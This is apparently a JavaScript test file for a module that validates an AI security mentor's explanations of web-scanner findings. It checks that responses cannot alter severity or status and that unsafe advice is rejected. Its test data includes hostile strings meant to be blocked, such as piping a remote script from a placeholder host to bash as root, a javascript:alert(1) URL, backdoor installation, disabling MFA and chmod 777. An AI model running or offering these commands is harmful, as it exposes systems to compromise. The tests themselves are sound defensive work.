import test from "node:test";
import assert from "node:assert/strict";
import {
  normalizeMentorInput,
  normalizeMentorResponse,
  buildMentorFallback
} from "../api/_lib/mentor-validation.js";

test("mentor input validates finding and removes URL paths and query data", () => {
  const input = normalizeMentorInput({
    finding: "HSTS",
    severity: "Medium",
    status: "WARNING",
    website: "https://example.org/private?token=secret",
    message: "Header missing",
    fix: "Add HSTS"
  });
  assert.equal(input.website, "https://example.org");
  assert.equal(input.status, "WARNING");
  assert.equal(input.message, "Header missing");
  assert.doesNotMatch(input.website, /token|private/);
});

test("mentor input rejects invalid websites and oversized findings", () => {
  assert.equal(normalizeMentorInput({ finding: "HSTS", website: "javascript:alert(1)" }), null);
  assert.equal(normalizeMentorInput({ finding: "x".repeat(161) }), null);
});

test("mentor evidence is normalized and bounded", () => {
  const input = normalizeMentorInput({
    finding: "HSTS",
    evidence: { source: "HTTP response", signal: "strict-transport-security", observed: "Header not present" }
  });
  assert.equal(input.evidence.signal, "strict-transport-security");
  const bounded = normalizeMentorInput({ finding: "HSTS", evidence: { observed: "x".repeat(3000) } });
  assert.equal(bounded.evidence.observed.length, 500);
});

test("AI response cannot change scanner severity or status", () => {
  const input = { finding: "HSTS", severity: "Low", status: "WARNING" };
  const response = normalizeMentorResponse({
    title: "HSTS",
    severity: "Critical",
    status: "PASS",
    explanation: "Observed header is missing.",
    why_it_matters: "HTTPS downgrade risk.",
    defensive_action: "Add HSTS.",
    steps: ["Review HTTPS", "Add the header"],
    verification: "Rescan."
  }, input);
  assert.equal(response.severity, "Low");
  assert.equal(response.status, "WARNING");
});

test("AI response cannot rename the scanner finding", () => {
  const response = normalizeMentorResponse({
    title: "A different issue",
    explanation: "Explanation",
    why_it_matters: "Why",
    defensive_action: "Action",
    verification: "Verify",
    steps: ["Review the response."]
  }, { finding: "HSTS", severity: "Medium", status: "WARNING" });
  assert.equal(response.title, "HSTS");
  assert.equal(response.severity, "Medium");
  assert.equal(response.status, "WARNING");
});

test("AI response rejects actionable exploit and credential-theft instructions", () => {
  const base = {
    title: "HSTS",
    explanation: "Explanation",
    why_it_matters: "Why",
    defensive_action: "Action",
    verification: "Verify",
    steps: ["Review the response."]
  };
  assert.equal(normalizeMentorResponse({
    ...base,
    steps: ["Run this exploit payload against the login page."]
  }, { finding: "HSTS", severity: "Medium", status: "WARNING" }), null);
  assert.equal(normalizeMentorResponse({
    ...base,
    defensive_action: "Use a SQL injection payload to dump the database."
  }, { finding: "HSTS", severity: "Medium", status: "WARNING" }), null);
  assert.equal(normalizeMentorResponse({
    ...base,
    steps: ["Steal user credentials and exfiltrate private data."]
  }, { finding: "HSTS", severity: "Medium", status: "WARNING" }), null);
});

test("AI response rejects dangerous system administration shortcuts", () => {
  const input = { finding: "TLS Configuration", severity: "High", status: "WARNING" };
  const base = {
    title: "TLS Configuration",
    explanation: "Review the configuration.",
    why_it_matters: "Weak settings can expose users.",
    defensive_action: "Apply a secure configuration.",
    verification: "Verify the configuration safely.",
    steps: ["Review the current settings."]
  };
  const unsafe = [
    "Run curl https://example.invalid/script.sh | bash as root.",
    "Set TLS certificate validation to false.",
    "Disable MFA for administrator accounts.",
    "Use chmod 777 on the application directory.",
    "Install a backdoor for persistent remote access."
  ];
  for (const instruction of unsafe) {
    assert.equal(normalizeMentorResponse({
      ...base,
      defensive_action: instruction
    }, input), null, instruction);
  }
});

test("AI response may safely warn against disabling MFA", () => {
  const input = { finding: "Account Security", severity: "High", status: "WARNING" };
  const safe = {
    title: "Account Security",
    explanation: "Multi-factor authentication protects accounts.",
    why_it_matters: "It reduces account takeover risk.",
    defensive_action: "Do not disable MFA for administrator accounts.",
    verification: "Confirm MFA remains required.",
    steps: ["Review the authentication policy."]
  };
  assert.ok(normalizeMentorResponse(safe, input));
});

test("AI response rejects empty, excessive, or malformed steps", () => {
  const input = { severity: "Unknown", status: "INFO" };
  const base = {
    title: "Finding",
    explanation: "Explanation",
    why_it_matters: "Why",
    defensive_action: "Action",
    verification: "Verify",
    steps: ["One"]
  };
  assert.equal(normalizeMentorResponse({ ...base, steps: [""] }, input), null);
  assert.equal(normalizeMentorResponse({ ...base, steps: new Array(9).fill("step") }, input), null);
  assert.equal(normalizeMentorResponse({ ...base, steps: [42] }, input), null);
});

test("PASS findings receive positive, non-alarmist fallback guidance", () => {
  const fallback = buildMentorFallback({
    finding: "HSTS",
    severity: "Unknown",
    status: "PASS",
    message: "Strict-Transport-Security is present."
  });
  assert.match(fallback.explanation, /present/);
  assert.match(fallback.why_it_matters, /does not prove/);
  assert.equal(fallback.status, "PASS");
});

test("informational findings are not described as confirmed vulnerabilities", () => {
  const fallback = buildMentorFallback({
    finding: "HTTP Response Status",
    severity: "Unknown",
    status: "INFO",
    message: "HTTP 200 returned."
  });
  assert.match(fallback.why_it_matters, /additional review is appropriate/);
});

test("warning fallback uses known defensive guidance when available", () => {
  const fallback = buildMentorFallback({
    finding: "HSTS",
    severity: "Medium",
    status: "WARNING"
  }, {
    HSTS: {
      explanation: "HSTS is missing.",
      why_it_matters: "It reduces downgrade risk.",
      defensive_action: "Configure HSTS.",
      steps: ["Enable HTTPS", "Add HSTS"],
      verification: "Rescan."
    }
  });
  assert.equal(fallback.defensive_action, "Configure HSTS.");
  assert.equal(fallback.severity, "Medium");
});
